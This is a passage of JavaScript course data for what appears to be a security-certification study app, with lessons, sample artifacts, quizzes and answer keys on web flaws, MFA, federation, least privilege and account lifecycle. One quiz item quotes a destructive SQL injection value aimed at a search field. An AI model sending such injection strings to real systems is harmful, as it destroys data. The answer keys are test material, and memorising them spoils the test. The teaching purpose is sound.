        { q: "The session cookie is set with SameSite=None; Secure and /transfer has no CSRF token. Which attack works?", o: ["A page on another origin can POST to /transfer while the victim's browser attaches the session cookie", "The attacker reads the transfer confirmation page cross-origin from their own site", "The attacker brute-forces the sid value offline from captured traffic", "The attacker downgrades the connection to HTTP and replays the cookie"], a: 0, why: "SameSite=None sends the cookie on all cross-site requests, so forged form posts carry full authentication — exactly what a token defends against." },
        { q: "A teammate proposes replacing CSRF tokens with a check that the Origin header equals the app's domain. Why is the token stronger?", o: ["Tokens are encrypted; Origin headers are transmitted in plaintext", "Origin can be absent on some requests and is client-controlled; an unpredictable per-session token cannot be forged cross-site", "Tokens travel in the URL so intermediaries can verify them", "Origin checks fail behind CDNs that rewrite headers"], a: 1, why: "Origin is attacker-influenced and not always present; a cryptographically random token bound to the session is unguessable from another origin." },
      ],
    },

    ],

    challenge: [
      { q: "POST /api/search with a q of '; DROP TABLE logs;-- returns 500, yet the logs table survives and the app builds queries by concatenation. Best reading of the 500?", o: ["The DROP TABLE executed silently and the 500 is a cache miss", "Most drivers send one statement per query() call, so the batch failed — but the error-based response still confirms injection", "The WAF blocked the payload after rewriting it", "The logs table is read-only for the application user"], a: 1, why: "Stacked queries often fail under single-statement APIs — the error itself is the injection oracle. Fix with parameter binding regardless." },
      { q: "Stored XSS via a user-profile bio renders on every visitor's profile page. Which combination fixes it durably?", o: ["Strip all angle brackets from the bio at input time", "Context-aware output encoding on render, plus CSP with nonces and HttpOnly cookies as the backstop", "Sanitize on input only and trust the database thereafter", "HTML-escape the value once before storing it in the database"], a: 1, why: "Encode at the output context (that is where the vulnerability lives) and use CSP/HttpOnly as defense in depth. Input stripping corrupts data and misses other sinks." },
      { q: "The access log shows 'GET /admin/export?uid=337' returning another org's data to a valid session. Which change actually closes the IDOR?", o: ["Validate that uid parses as an integer before querying", "Scope the query by the authenticated user's org inside the database call itself", "Switch the export endpoint from GET to POST", "Return 404 for every /admin/export request from non-admins"], a: 1, why: "Only server-side scoping changes what the query can return; type validation, verbs and blanket 404s do not fix authorization." },
      { q: "After enabling SameSite=Lax, CSRF reports stop, but a partner embedding your dashboard in an iframe breaks. Why?", o: ["Lax blocks all cross-site iframe loads at the network layer", "Cookies are not sent on cross-site iframe/subresource requests under Lax, so the dashboard loads unauthenticated — use SameSite=None; Secure plus CSRF tokens", "iframes strip Set-Cookie headers from every response", "Lax requires HSTS on the embedding parent page"], a: 1, why: "Lax only sends cookies on top-level safe navigations; embedded frames need None; Secure — which reopens CSRF, so tokens must return." },
      { q: "A pentester shows that your OAuth authorization endpoint accepts any redirect_uri and tokens end up on attacker-controlled domains. The fix?", o: ["Hash the redirect_uri parameter before redirecting", "Strictly allowlist exact, pre-registered redirect_uri values per client", "Require a state parameter to match on callback", "Migrate the flow from authorization code to implicit"], a: 1, why: "Exact-match allowlists stop token theft via open redirects; state protects against CSRF in the flow, and implicit is deprecated, not safer." },
    ],
  },

  /* ---------------- iam ---------------- */
  {
    id: "iam", title: "Identity & Access Management", code: "IAM",
    skill: "Read a token, IAM policy or MFA coverage export and name the weakest identity control, how it is exploited, and the control that closes it.",
    blurb: "MFA, federation, least privilege and the account lifecycle that keeps grants honest.",
    tags: "mfa totp fido2 passkey phishing resistant saml oauth oidc jwt rbac least privilege access review joiner mover leaver scim provisioning",
    subs: [

    {
      id: "mfa", title: "Passwords, MFA & phishing resistance", mins: 6,
      intro: `<p>Modern password guidance (NIST 800-63B) is length plus breach screening, not composition theater. MFA multiplies attack cost, but factor types differ sharply: SMS and push can be relayed or fatigued; FIDO2/WebAuthn binds the ceremony to the origin and is phishing-resistant in practice.</p>`,
      explain: `<div class="explain">
        <h4>Passwords done right</h4>
        <p>NIST 800-63B replaced composition theater with length, usability and breach screening: minimum of 8 characters for user-chosen and 15 for machine-generated secrets, long passphrases and all characters allowed, new passwords checked against breached-corpus lists, and forced periodic rotation dropped because it drives predictable patterns rather than security. Rate limiting and lockout policy slow online guessing, but credential stuffing replays breached credentials at scale, so screening beats complexity rules.</p>
        <h4>Factor types, ranked</h4>
        <ul>
        <li>FIDO2/WebAuthn passkeys and security keys: the strongest. The private key never leaves the device and the signature is bound to the origin's RP ID, so a lookalike site's challenge is worthless elsewhere. Phishing-resistant by construction.</li>
        <li>TOTP apps: 30-second codes from a shared seed. Better than SMS, still relayable in real time by a live phishing proxy.</li>
        <li>Push approval: convenient, but fatigue attacks spam prompts until one lands. Number matching raises the bar.</li>
        <li>SMS: relayable, hijackable through SIM swaps, the weakest enrolled factor. Use it last, not first.</li>
        </ul>
        <h4>How attacks actually run</h4>
        <p>A phish harvests a password; an adversary-in-the-middle proxy relays the TOTP code or push approval in real time; the attacker logs in as the user. MFA fatigue spams pushes at 03:00 until the fourth one is approved. Spraying tries a few passwords across thousands of accounts to stay under lockout thresholds. Unenrolled accounts shortcut all of it: a phished password alone is sufficient.</p>
        <h4>Mistakes and exam traps</h4>
        <ul>
        <li>Treating MFA coverage as binary: the account with no second factor is the phish that succeeds.</li>
        <li>Exam trap: the FIDO2 ceremony is phishing-resistant, but users can still be talked into enrolling an attacker's key. Verify enrollment changes.</li>
        <li>After a successful phish: reset the password, revoke sessions and tokens, check MFA re-enrollment and mailbox forwarding rules.</li>
        </ul>
      <p>Rollout guidance: enroll everyone first so no uncovered accounts remain, then walk the estate up the factor ladder, starting with administrators, finance and remote access. Recovery flows are the forgotten half of MFA: a second factor that can be reset with a phone call is just a second password, so recovery must require proof of identity and trigger an alert on every use.</p>
      </div>`,
      simple: { title: "Two factors", svg: `<svg viewBox="0 0 720 140" xmlns="http://www.w3.org/2000/svg"><rect x="60" y="35" width="160" height="70" fill="none" stroke="hsl(217 32% 30%)"/><text x="140" y="74" text-anchor="middle" fill="hsl(215 20% 65%)" font-family="monospace" font-size="14">PASSWORD</text><line x1="220" y1="70" x2="280" y2="70" stroke="hsl(217 32% 30%)"/><polygon points="280,70 270,65 270,75" fill="hsl(217 32% 30%)"/><rect x="280" y="35" width="160" height="70" fill="none" stroke="hsl(142 76% 36%)"/><text x="360" y="74" text-anchor="middle" fill="hsl(142 76% 36%)" font-family="monospace" font-size="14">FACTOR 2</text><line x1="440" y1="70" x2="500" y2="70" stroke="hsl(217 32% 30%)"/><polygon points="500,70 490,65 490,75" fill="hsl(217 32% 30%)"/><rect x="500" y="35" width="160" height="70" fill="none" stroke="hsl(217 32% 30%)"/><text x="580" y="74" text-anchor="middle" fill="hsl(215 20% 65%)" font-family="monospace" font-size="14">ACCESS</text></svg>` },
      artifact: {
        caption: "AD password policy + MFA coverage export",
        type: "table",
        body: `# Get-ADDefaultDomainPasswordPolicy (excerpt)\nMinPasswordLength      : 8\nPasswordHistoryCount   : 24\nComplexityEnabled      : True\nLockoutThreshold       : 10\nLockoutDuration        : 00:05:00\n\n# mfa-coverage.csv\nupn,factor,registered\na.nunes@corp.io,TOTP,yes\nm.okafor@corp.io,<span class="err">SMS,yes</span>\ns.patel@corp.io,FIDO2,yes\n<span class="err">r.diaz@corp.io,(none),no</span>`,
        notes: `<p><span class="an">Read</span>A 5-minute lockout window makes spraying slow, not impossible — 9 guesses per account per window across thousands of accounts still lands. Coverage is the real gap: <strong>r.diaz has no second factor at all</strong>, and SMS for m.okafor is the weakest enrolled type.</p>`,
      },
      recall: `Length and breach screening beat composition rules. MFA quality: FIDO2/passkeys &gt; TOTP &gt; push (fatigable) &gt; SMS. Unenrolled accounts are the phish that succeeds.`,
      quiz: [
        { q: "After a successful credential phish, which account in the artifact gives the attacker the cleanest path?", o: ["a.nunes — TOTP codes rotate every 30 seconds", "r.diaz — no MFA is enrolled, so the phished password is sufficient", "s.patel — FIDO2 requires possession of the registered key", "m.okafor — SMS codes are sometimes delayed by carriers"], a: 1, why: "No second factor means single-factor compromise. TOTP can be phished in real time but at least gates; FIDO2 gates hardest." },
        { q: "Why is FIDO2 called phishing-resistant while TOTP is not?", o: ["FIDO2 keys are hardware and therefore impossible to clone", "FIDO2 signs a challenge bound to the origin's RP ID, so a fake site's ceremony cannot be replayed to the real one", "TOTP seeds expire every 90 days by policy", "FIDO2 disables password authentication entirely at the IdP"], a: 1, why: "The signature is origin-bound, so credential material harvested on a lookalike domain is worthless there — TOTP codes, by contrast, can be relayed live." },
        { q: "A user reports three unexplained MFA push prompts at 03:00, then approves the fourth to stop the noise. What is this, and the right fix?", o: ["A service account retry loop — throttle the VPN gateway", "Push bombing / MFA fatigue — fix with number matching or passkeys, reset the session, and investigate the login", "A broken push provider — re-enroll the user in SMS", "Credential spraying — raise the lockout threshold to 20"], a: 1, why: "Approval-spam wears the user down; number matching or phishing-resistant factors kill the technique, and the approved login needs review." },
      ],
    },

    {
      id: "federation", title: "SSO & federation: SAML, OAuth, OIDC", mins: 7,
      intro: `<p>OAuth 2.0 is delegated authorization (access tokens); OIDC layers identity on top (ID tokens); SAML is the XML predecessor doing the same job. The security work is validation: signature, issuer, audience, expiry — every field, on every request, server-side.</p>`,
      explain: `<div class="explain">
        <h4>What each protocol is</h4>
        <p>OAuth 2.0 delegates authorization: a user or client grants an application scoped access to an API via access tokens, without sharing passwords. OIDC layers authentication on top: the ID token, a signed JWT, says who the user is. SAML is the XML predecessor used widely in enterprise SSO; SAML assertions and OIDC ID tokens do the same job in different formats. Login ("sign in with SSO") means OIDC or SAML; API access means OAuth.</p>
        <h4>Grant types</h4>
        <ul>
        <li>Authorization code plus PKCE: the standard for web and mobile/SPA clients. PKCE adds a code verifier so an intercepted authorization code is useless without it; mandatory for public clients with no secret.</li>
        <li>Client credentials: service-to-service access with no user involved.</li>
        <li>Implicit and resource-owner-password grants: deprecated. Implicit exposes tokens in the URL fragment; avoid both in new builds.</li>
        <li>Refresh tokens: long-lived, stored securely, rotated on use where supported.</li>
        </ul>
        <h4>Validation, every request</h4>
        <p>Verify the signature against the issuer's JWKS, then check <code>iss</code> matches the configured IdP, <code>aud</code> matches your client, and <code>exp</code> has not passed, plus <code>nonce</code> where the flow uses one. Every field, server-side, every time. <code>aud</code> is what stops a token minted for another service from being replayed into yours; claims like <code>groups</code> drive authorization only after all checks pass.</p>
        <h4>Mistakes and exam traps</h4>
        <ul>
        <li>Algorithm confusion: accepting <code>alg:none</code> or trusting the token's own header algorithm. Pin the configured algorithm server-side.</li>
        <li>Valid signature, wrong issuer or audience: still reject. Those fields route the token; a foreign token is foreign even when correctly signed.</li>
        <li><code>redirect_uri</code> must be an exact, pre-registered allowlist per client; sloppy matching leaks codes and tokens through open redirects.</li>
        <li>Extending <code>exp</code> client-side or re-signing tokens in the app: lifetimes belong to the validation layer and the refresh flow.</li>
        </ul>
      <p>SAML specifics worth knowing: assertions are signed XML; validate the signature over the assertion itself, check the NotOnOrAfter window, the recipient and the audience restrictions, and stay alert to XML signature wrapping, where an attacker repositions a legitimate signature around an assertion of their own making.</p>
      </div>`,
      simple: { title: "Identity broker", svg: `<svg viewBox="0 0 720 140" xmlns="http://www.w3.org/2000/svg"><rect x="60" y="35" width="160" height="70" fill="none" stroke="hsl(217 32% 30%)"/><text x="140" y="74" text-anchor="middle" fill="hsl(215 20% 65%)" font-family="monospace" font-size="14">APP</text><line x1="220" y1="70" x2="280" y2="70" stroke="hsl(217 32% 30%)"/><polygon points="280,70 270,65 270,75" fill="hsl(217 32% 30%)"/><rect x="280" y="35" width="160" height="70" fill="none" stroke="hsl(142 76% 36%)"/><text x="360" y="74" text-anchor="middle" fill="hsl(142 76% 36%)" font-family="monospace" font-size="14">IDP</text><line x1="440" y1="70" x2="500" y2="70" stroke="hsl(217 32% 30%)"/><polygon points="500,70 490,65 490,75" fill="hsl(217 32% 30%)"/><rect x="500" y="35" width="160" height="70" fill="none" stroke="hsl(217 32% 30%)"/><text x="580" y="74" text-anchor="middle" fill="hsl(215 20% 65%)" font-family="monospace" font-size="14">TOKEN</text></svg>` },
      artifact: {
        caption: "decoded OIDC ID token (payload)",
        type: "code",
        body: `# id_token issued by idp.corp.io to client app-portal (RS256)\n{\n  "iss": "https://idp.corp.io",\n  "sub": "9f2c1a7e",\n  <span class="hl">"aud": "app-portal",</span>\n  "exp": 1766610000,\n  "iat": 1766606400,\n  "email": "m.okafor@corp.io",\n  "groups": ["finance", "vpn-users"]\n}\n\n# checks that must run server-side on every request\nverify_rs256_sig(token, idp_jwks) &amp;&amp; iss == "https://idp.corp.io"\n&amp;&amp; aud == "app-portal" &amp;&amp; now &lt; exp`,
        notes: `<p><span class="an">Read</span><code>aud</code> scopes a token to one client — a token minted for <code>app-portal</code> must be rejected by any other service even with a valid signature. <code>groups</code> drives authorization; trusting such claims from an unverified issuer is how privilege walks in.</p>`,
      },
      diagram: { title: "OIDC authorization code flow", svg: `<svg viewBox="0 0 720 180" xmlns="http://www.w3.org/2000/svg"><rect x="20" y="40" width="120" height="44" fill="none" stroke="hsl(217 32% 30%)"/><text x="80" y="67" text-anchor="middle" fill="hsl(215 20% 65%)" font-family="monospace" font-size="12">browser</text><line x1="140" y1="62" x2="220" y2="62" stroke="hsl(217 32% 30%)"/><polygon points="220,62 210,57 210,67" fill="hsl(217 32% 30%)"/><rect x="220" y="40" width="150" height="44" fill="none" stroke="hsl(217 32% 30%)"/><text x="295" y="67" text-anchor="middle" fill="hsl(215 20% 65%)" font-family="monospace" font-size="12">RP app-portal</text><line x1="370" y1="62" x2="460" y2="62" stroke="hsl(217 32% 30%)"/><polygon points="460,62 450,57 450,67" fill="hsl(217 32% 30%)"/><text x="415" y="52" text-anchor="middle" fill="hsl(215 20% 65%)" font-family="monospace" font-size="11">redirect + client_id</text><rect x="460" y="40" width="150" height="44" fill="none" stroke="hsl(142 76% 36%)"/><text x="535" y="67" text-anchor="middle" fill="hsl(215 20% 65%)" font-family="monospace" font-size="12">IdP idp.corp.io</text><line x1="535" y1="84" x2="535" y2="130" stroke="hsl(217 32% 30%)"/><line x1="535" y1="130" x2="300" y2="130" stroke="hsl(217 32% 30%)"/><polygon points="300,130 310,125 310,135" fill="hsl(217 32% 30%)"/><text x="420" y="124" text-anchor="middle" fill="hsl(215 20% 65%)" font-family="monospace" font-size="11">code -&gt; token exchange</text><text x="420" y="155" text-anchor="middle" fill="hsl(215 20% 65%)" font-family="monospace" font-size="11">id_token (JWT, RS256)</text></svg>` },
      recall: `OAuth = delegated authorization; OIDC = identity on top; SAML = XML predecessor. Validate signature, issuer, audience and expiry server-side on every request — no field is optional.`,
      quiz: [
        { q: "Your API receives an ID token whose signature verifies, but iss is https://auth.legacy.corp.io while you configured https://idp.corp.io. Correct handling?", o: ["Accept it — the valid signature is what proves authenticity", "Reject it — the issuer must match the configured IdP exactly, not merely any signer you happen to trust", "Accept after checking exp, since iss is informational", "Downgrade the resulting session to read-only until verified"], a: 1, why: "Audience and issuer are the token's routing labels; a valid signature from the wrong issuer is a token you were never meant to accept." },
        { q: "Product asks whether to use OAuth 2.0 or OIDC for 'sign in with corporate SSO'. Correct framing?", o: ["OAuth 2.0 — access tokens are the identity credential", "OIDC — you need authentication; OAuth 2.0 alone authorizes API access and proves nothing about who the user is", "SAML, because OAuth is deprecated for new builds", "Either — the two token types are interchangeable"], a: 1, why: "Login is authentication, which is OIDC's ID token; OAuth access tokens authorize scope against APIs and are not proof of user identity." },
        { q: "In the artifact, exp minus iat is 3600 seconds. What is correct handling when the token expires?", o: ["Extend exp client-side — expiry is advisory for good UX", "Require re-authentication or a proper refresh flow; never extend or re-sign tokens in the application", "Cache the token and keep accepting it for another grace hour", "Switch the signing algorithm to HS256 so validity can be lengthened"], a: 1, why: "Lifetime is enforced at validation time; apps either exchange a refresh token or send the user back to the IdP." },
      ],
    },

    {
      id: "leastpriv", title: "RBAC, least privilege & access reviews", mins: 6,
      intro: `<p>Least privilege means every identity holds the minimum permissions for its current task — and nothing accumulates after the task ends. RBAC groups permissions into roles; access reviews are the enforcement mechanism that removes grants which outlived their purpose.</p>`,
      explain: `<div class="explain">
        <h4>The principle</h4>
        <p>Least privilege: every identity, whether user, service or workload, holds the minimum permissions needed for its current task, and nothing survives after the task ends. Default deny, explicit grants. RBAC implements it at scale by bundling permissions into roles; identities inherit from roles instead of collecting individual grants, which makes review and revocation tractable. ABAC adds attributes (department, environment, time) for the cases roles express poorly.</p>
        <h4>How over-privilege accumulates</h4>
        <p>Creep is gradual: temporary projects become permanent, movers keep old-team rights alongside new ones, and "just make it admin" shortcuts ship to production. The countermeasures are process, not technology: joiner-mover-leaver driven provisioning, and scheduled access reviews where a manager confirms or revokes each grant. Reviews exist to delete things; a review nobody acts on is calendar theater.</p>
        <h4>Reading a policy for excess</h4>
        <ul>
        <li>Wildcard resources (<code>"*"</code>) make every scoping statement decorative. Name the specific ARNs.</li>
        <li>Power actions in service roles: <code>iam:PassRole</code> lets a workload adopt any role's permissions, which is privilege escalation in one API call; <code>iam:CreateRole</code> compounds it.</li>
        <li>Read-only is not safe by definition: reading secrets stores, snapshots and instance metadata is a lateral-movement jackpot.</li>
        <li>Separation of duties: no single identity should build, approve and deploy the same change.</li>
        </ul>
        <h4>Mistakes and exam traps</h4>
        <ul>
        <li>One god-role for convenience. Split by function (deploy, read-only, incident) and scope by resource.</li>
        <li>Know which layer caps which principal: role policies grant, permissions boundaries and SCPs cap.</li>
        <li>Exam trap: the fix for engineers holding both dev-ro and dev-rw is role redesign (write implies read) plus reconciliation, not deleting a group or documenting exceptions.</li>
        <li>Service accounts deserve the same reviews as humans; in practice they are usually worse.</li>
        </ul>
      <p>Temporary elevation is the pressure valve that keeps least privilege livable: just-in-time access with approval and automatic expiry gives engineers what a task needs without a permanent grant. Where the platform supports it, prefer conditional or attribute-based rules (managed device, known location, right role) over static membership, and review what those conditions actually verify, because a condition nobody tested is a grant nobody meant to give.</p>
      </div>`,
      simple: { title: "Least privilege", svg: `<svg viewBox="0 0 720 140" xmlns="http://www.w3.org/2000/svg"><rect x="60" y="35" width="160" height="70" fill="none" stroke="hsl(217 32% 30%)"/><text x="140" y="74" text-anchor="middle" fill="hsl(215 20% 65%)" font-family="monospace" font-size="14">USER</text><line x1="220" y1="70" x2="280" y2="70" stroke="hsl(217 32% 30%)"/><polygon points="280,70 270,65 270,75" fill="hsl(217 32% 30%)"/><rect x="280" y="35" width="160" height="70" fill="none" stroke="hsl(217 32% 30%)"/><text x="360" y="74" text-anchor="middle" fill="hsl(215 20% 65%)" font-family="monospace" font-size="14">ROLE</text><line x1="440" y1="70" x2="500" y2="70" stroke="hsl(217 32% 30%)"/><polygon points="500,70 490,65 490,75" fill="hsl(217 32% 30%)"/><rect x="500" y="35" width="160" height="70" fill="none" stroke="hsl(142 76% 36%)"/><text x="580" y="74" text-anchor="middle" fill="hsl(142 76% 36%)" font-family="monospace" font-size="14">MIN GRANT</text></svg>` },
      artifact: {
        caption: "aws iam get-role-policy ci-deploy (excerpt)",
        type: "policy",
        body: `{\n  "Version": "2012-10-17",\n  "Statement": [{\n    "Effect": "Allow",\n    "Action": [\n      "s3:GetObject", "s3:PutObject",\n      <span class="err">"s3:DeleteObject", "iam:PassRole", "iam:CreateRole"</span>\n    ],\n    "Resource": [\n      "arn:aws:s3:::ci-artifacts/*",\n      <span class="hl">"*"</span>\n    ]\n  }]\n}`,
        notes: `<p><span class="an">Read</span>A CI deploy role needs get/put on one bucket. It can instead <strong>delete objects anywhere</strong> and pass or create IAM roles — <code>iam:PassRole</code> with a wildcard resource is privilege escalation in one API call. The trailing <code>"*"</code> resource makes the s3 scoping decorative.</p>`,
      },
      recall: `Grant by role, review on a schedule, remove on role change. Wildcards and power actions (PassRole, DeleteObject) in a CI role are escalation paths, not conveniences.`,
      quiz: [
        { q: "Which single removal from the artifact's policy most reduces privilege-escalation risk?", o: ["s3:GetObject — read access leaks stored data", "iam:PassRole — attaching any role to a workload grants that role's full permissions", "s3:PutObject — although writes are the role's stated purpose", "The Version field — 2012-10-17 is a legacy dialect"], a: 1, why: "PassRole lets the CI role adopt arbitrary IAM roles' permissions — a direct escalation primitive. GetObject/PutObject are the job." },
        { q: "A quarterly review finds an engineer, transferred to engineering in December, still in finance-ro. What is this called and what closes it?", o: ["Privilege creep — revoke the stale group membership after confirming the current role", "Separation of duties — require dual approval before the next login", "A permissions boundary — attach a managed policy to cap the account", "Break-glass access — document it as an emergency path"], a: 0, why: "Rights that survive a role change are privilege creep; reviews exist precisely to revoke them. SoD and boundaries address different problems." },
        { q: "Why does a 'read-only' role still deserve an access review?", o: ["Reads cannot be logged by CloudTrail", "Read access to secrets stores, metadata services and backups is often enough to pivot or exfiltrate", "Read-only roles cannot be assumed through federation", "CloudWatch requires write access to record read events"], a: 1, why: "Reading a secrets manager, snapshot or instance metadata is a lateral-movement jackpot; read is a scope, not a safety rating." },
      ],
    },

    {
      id: "lifecycle", title: "Account lifecycle & provisioning", mins: 6,
      intro: `<p>Accounts follow joiner-mover-leaver. Provisioning should be driven from one source of truth (HR) through automated sync — SCIM, directory connectors — with de-provisioning wired to the termination event, because orphaned accounts are the control that fails silently.</p>`,
      explain: `<div class="explain">
        <h4>Joiner, mover, leaver</h4>
        <p>Every account travels three transitions. Joiner: provision from a role template on hire. Mover: reconcile, granting the new role and removing the old one in the same change. Leaver: disable and revoke on the termination event, same day. The control that fails silently is the last one: nothing breaks when an orphaned account stays active, which is exactly why every audit finds orphaned accounts.</p>
        <h4>Provisioning architecture</h4>
        <p>Drive identity from one source of truth, the HR system, through automated sync: SCIM to the IdP and SaaS applications, directory connectors for AD and LDAP. Event-driven beats batch: a nightly CSV import still leaves leavers with days of access, while a termination event triggers same-day disablement, with an alert when the sync itself fails. Manual ticket flows depend on memory and are where the gaps hide.</p>
        <h4>The special accounts</h4>
        <ul>
        <li>Service accounts: no MFA by nature, passwords rarely rotated, interactive logon rights sprawling. Prefer workload identities (keys, certificates, managed identities) with scoped rights and no interactive logon.</li>
        <li>Break-glass administrators: enabled, monitored, credentials rotated after every use, alerting on login, and a test login at least annually. A disabled or unmonitored break-glass account is an outage risk or a silent backdoor.</li>
        <li>Shared accounts: attribution dies with them. Eliminate them or bind them to individual credentials behind the scenes.</li>
        </ul>
        <h4>Mistakes and exam traps</h4>
        <ul>
        <li>Disabling instead of deleting is acceptable, but verify group memberships, tokens and API keys, which outlive the account status flag.</li>
        <li>Movers are forgotten leavers-in-waiting: reconcile at every role change, as the artifact's stale finance-ro membership shows.</li>
        <li>Exam trap: proof of orphaning is post-termination activity with active status, not the DN path or a missing group.</li>
        </ul>
      <p>Metrics make the process visible: track time-to-disable after termination (target: same day), count accounts still active thirty days post-termination (target: zero), and review the service-account inventory quarterly with named owners. An account without an owner is an orphan in waiting, whatever its status flag currently says.</p>
      </div>`,
      simple: { title: "Hire to exit", svg: `<svg viewBox="0 0 720 140" xmlns="http://www.w3.org/2000/svg"><rect x="60" y="35" width="160" height="70" fill="none" stroke="hsl(217 32% 30%)"/><text x="140" y="74" text-anchor="middle" fill="hsl(215 20% 65%)" font-family="monospace" font-size="14">JOINER</text><line x1="220" y1="70" x2="280" y2="70" stroke="hsl(217 32% 30%)"/><polygon points="280,70 270,65 270,75" fill="hsl(217 32% 30%)"/><rect x="280" y="35" width="160" height="70" fill="none" stroke="hsl(217 32% 30%)"/><text x="360" y="74" text-anchor="middle" fill="hsl(215 20% 65%)" font-family="monospace" font-size="14">MOVER</text><line x1="440" y1="70" x2="500" y2="70" stroke="hsl(217 32% 30%)"/><polygon points="500,70 490,65 490,75" fill="hsl(217 32% 30%)"/><rect x="500" y="35" width="160" height="70" fill="none" stroke="hsl(142 76% 36%)"/><text x="580" y="74" text-anchor="middle" fill="hsl(142 76% 36%)" font-family="monospace" font-size="14">LEAVER</text></svg>` },
      artifact: {
        caption: "ldapsearch ou=people (excerpt)",
        type: "table",
        body: `dn: uid=j.turner,ou=people,dc=corp,dc=io\nuid: j.turner\n<span class="err">accountStatus: active</span>\nlastLogin: 2026-11-30T22:14Z   <span class="cm"># terminated 2026-11-02</span>\n\n<span class="hl">dn: uid=k.reyes,ou=people,dc=corp,dc=io\nuid: k.reyes\naccountStatus: active\nlastLogin: 2026-12-23T09:02Z\nmemberOf: cn=finance-ro,ou=groups,dc=corp,dc=io   # moved to engineering 12/01</span>`,
        notes: `<p><span class="an">Read</span>Two lifecycle failures in four entries: j.turner is a <strong>leaver never deprovisioned</strong> — still active four weeks after termination; k.reyes is a <strong>mover</strong> whose old finance-ro membership was never reconciled.</p>`,
      },
      diagram: { title: "Joiner, mover, leaver — where access drifts", svg: `<svg viewBox="0 0 720 180" xmlns="http://www.w3.org/2000/svg"><rect x="40" y="70" width="170" height="50" fill="none" stroke="hsl(217 32% 30%)"/><text x="125" y="92" text-anchor="middle" fill="hsl(215 20% 65%)" font-family="monospace" font-size="12">Joiner</text><text x="125" y="110" text-anchor="middle" fill="hsl(215 20% 65%)" font-family="monospace" font-size="11">birthright roles</text><line x1="210" y1="95" x2="280" y2="95" stroke="hsl(217 32% 30%)"/><polygon points="280,95 270,90 270,100" fill="hsl(217 32% 30%)"/><rect x="280" y="70" width="170" height="50" fill="none" stroke="hsl(217 32% 30%)"/><text x="365" y="92" text-anchor="middle" fill="hsl(215 20% 65%)" font-family="monospace" font-size="12">Mover</text><text x="365" y="110" text-anchor="middle" fill="hsl(215 20% 65%)" font-family="monospace" font-size="11">reconcile old + new</text><line x1="450" y1="95" x2="520" y2="95" stroke="hsl(217 32% 30%)"/><polygon points="520,95 510,90 510,100" fill="hsl(217 32% 30%)"/><rect x="520" y="70" width="170" height="50" fill="none" stroke="hsl(142 76% 36%)"/><text x="605" y="92" text-anchor="middle" fill="hsl(215 20% 65%)" font-family="monospace" font-size="12">Leaver</text><text x="605" y="110" text-anchor="middle" fill="hsl(215 20% 65%)" font-family="monospace" font-size="11">disable + revoke same day</text></svg>` },
      recall: `Provision from one source of truth; deprovision on the termination event; reconcile access at every role change. Orphaned accounts are the finding every audit finds.`,
      quiz: [
        { q: "Which attribute pair in the artifact proves j.turner's account is orphaned?", o: ["uid together with accountStatus", "lastLogin of 2026-11-30 against a 2026-11-02 termination, with accountStatus still active", "The absence of memberOf — leavers must hold no groups", "The dn path ou=people, which implies current employment"], a: 1, why: "Active status plus post-termination activity is the orphan signature; group membership and dn say nothing about employment." },
        { q: "HR feeds the IdP by weekly CSV, so leavers keep access up to six days. Which change most directly shrinks that window?", o: ["Run the same CSV import nightly instead of weekly", "Event-driven sync on HR termination events with a same-day SLA and an alert on sync failure", "Disable all accounts every Friday at close of business", "Require managers to file deprovisioning tickets within 24 hours"], a: 1, why: "Only event-driven deprovisioning removes the batch delay; nightly CSVs shrink but preserve it, and ticket-based flows depend on memory." },
        { q: "What keeps break-glass administrator accounts from becoming the weakest link?", o: ["A single shared password stored in the team vault", "No MFA, so responders can always log in during an outage", "Monitoring, credential rotation on every use, alerting, and a test login at least annually", "Disabled by default and enabled after ticket approval"], a: 2, why: "The control set is monitoring plus rotation-on-use plus periodic testing — a disabled or unmonitored break-glass account is either an outage risk or a silent backdoor." },
      ],
    },

    ],

    challenge: [
      { q: "An auditor samples a service account: password never rotated, no MFA, interactive logon rights on 12 servers. Highest-leverage change?", o: ["Rotate the password to 40 characters on a quarterly schedule", "Convert to a workload identity (key or certificate) with scoped rights and no interactive logon", "Add the account to a privileged-access monitoring group", "Rename it so credential-spray lists miss it"], a: 1, why: "Workload identities remove the password and the interactive surface entirely; rotation and monitoring manage the risk you could have deleted." },
      { q: "Your billing API accepts any token whose signature verifies, regardless of aud. Given the artifact claim set, what is the exploit?", ctx: `{"iss":"https://idp.corp.io","aud":"billing-api","groups":["finance-admin"]}`, o: ["Signature forgery through algorithm confusion", "A token minted for a different client — valid signature, wrong audience — is accepted, carrying its claims into your service", "Replay of expired tokens after clock drift", "A downgrade from RS256 to HS256 mid-session"], a: 1, why: "Audience validation is what stops cross-client token reuse; a validly signed token for another service is still a foreign token." },
      { q: "An access review shows 60% of engineers in both dev-ro and dev-rw groups. Root cause and fix?", o: ["Duplicate groups — delete dev-ro entirely", "Role-design flaw: overlapping grants without separation — redesign so write implies read, then reconcile memberships", "Engineers genuinely need both — document the exception", "Migrate every resource to attribute-based access control"], a: 1, why: "Overlapping roles breed creep; fix the model (write implies read) and reconcile. Exceptions and re-platforming defer the problem." },
      { q: "Push-fatigue attacks defeat your number-less MFA for administrators. Which factor do you standardize on?", o: ["TOTP with a 15-second refresh window", "FIDO2 security keys or platform passkeys, with number matching where push remains in use", "SMS codes to the registered phone number", "One-time codes delivered by email"], a: 1, why: "Origin-bound, unphishable factors end fatigue attacks outright; number matching is the fallback where push must stay." },
      { q: "Post-incident review of a phishing compromise: the user had SMS MFA and the attacker relayed the code in real time. Which control would have stopped this class of attack?", o: ["A 10-minute TOTP refresh interval", "FIDO2/WebAuthn — the ceremony is bound to the legitimate origin, so a lookalike site cannot relay it", "Longer SMS codes with a 60-second expiry", "Conditional access requiring a corporate IP range"], a: 1, why: "Origin binding is the property SMS and TOTP lack; relay attacks die at FIDO2. IP conditions help but are trivially satisfied by VPN pivots." },
    ],
  },

  /* ---------------- threats ---------------- */
  {
    id: "threats", title: "Threats, Malware & Social Engineering", code: "THR",
    skill: "Classify live malware, phishing and availability events from logs and headers, and pick the response that actually changes the outcome.",
    blurb: "Malware classes, phishing mechanics, extortion economics and availability attacks.",
    tags: "malware trojan worm rat ransomware lolbin sysmon phishing bec spf dkim dmarc ddos syn flood amplification dos",
    subs: [

    {
      id: "malware", title: "Malware taxonomy", mins: 6,
      intro: `<p>Classify malware by behavior, not filename: trojans masquerade as useful software, worms self-propagate, ransomware encrypts and extorts, RATs give interactive control, loaders fetch stages. Modern intrusions blend all of it with living-off-the-land binaries to stay quiet.</p>`,
      explain: `<div class="explain">
        <h4>Classify by behavior</h4>
